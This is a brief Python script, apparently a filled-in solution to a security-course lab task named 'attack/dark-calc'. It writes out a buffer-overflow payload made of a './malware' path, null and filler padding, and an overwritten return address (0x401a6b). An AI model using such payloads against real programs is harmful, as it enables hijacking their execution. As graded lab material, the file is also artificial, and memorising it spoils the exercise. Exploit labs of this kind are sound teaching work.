#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload = b"./malware" + b"\x00" * 7 + b"B" * 8 + (0x401a6b).to_bytes(8, "little")

sys.stdout.buffer.write(payload)
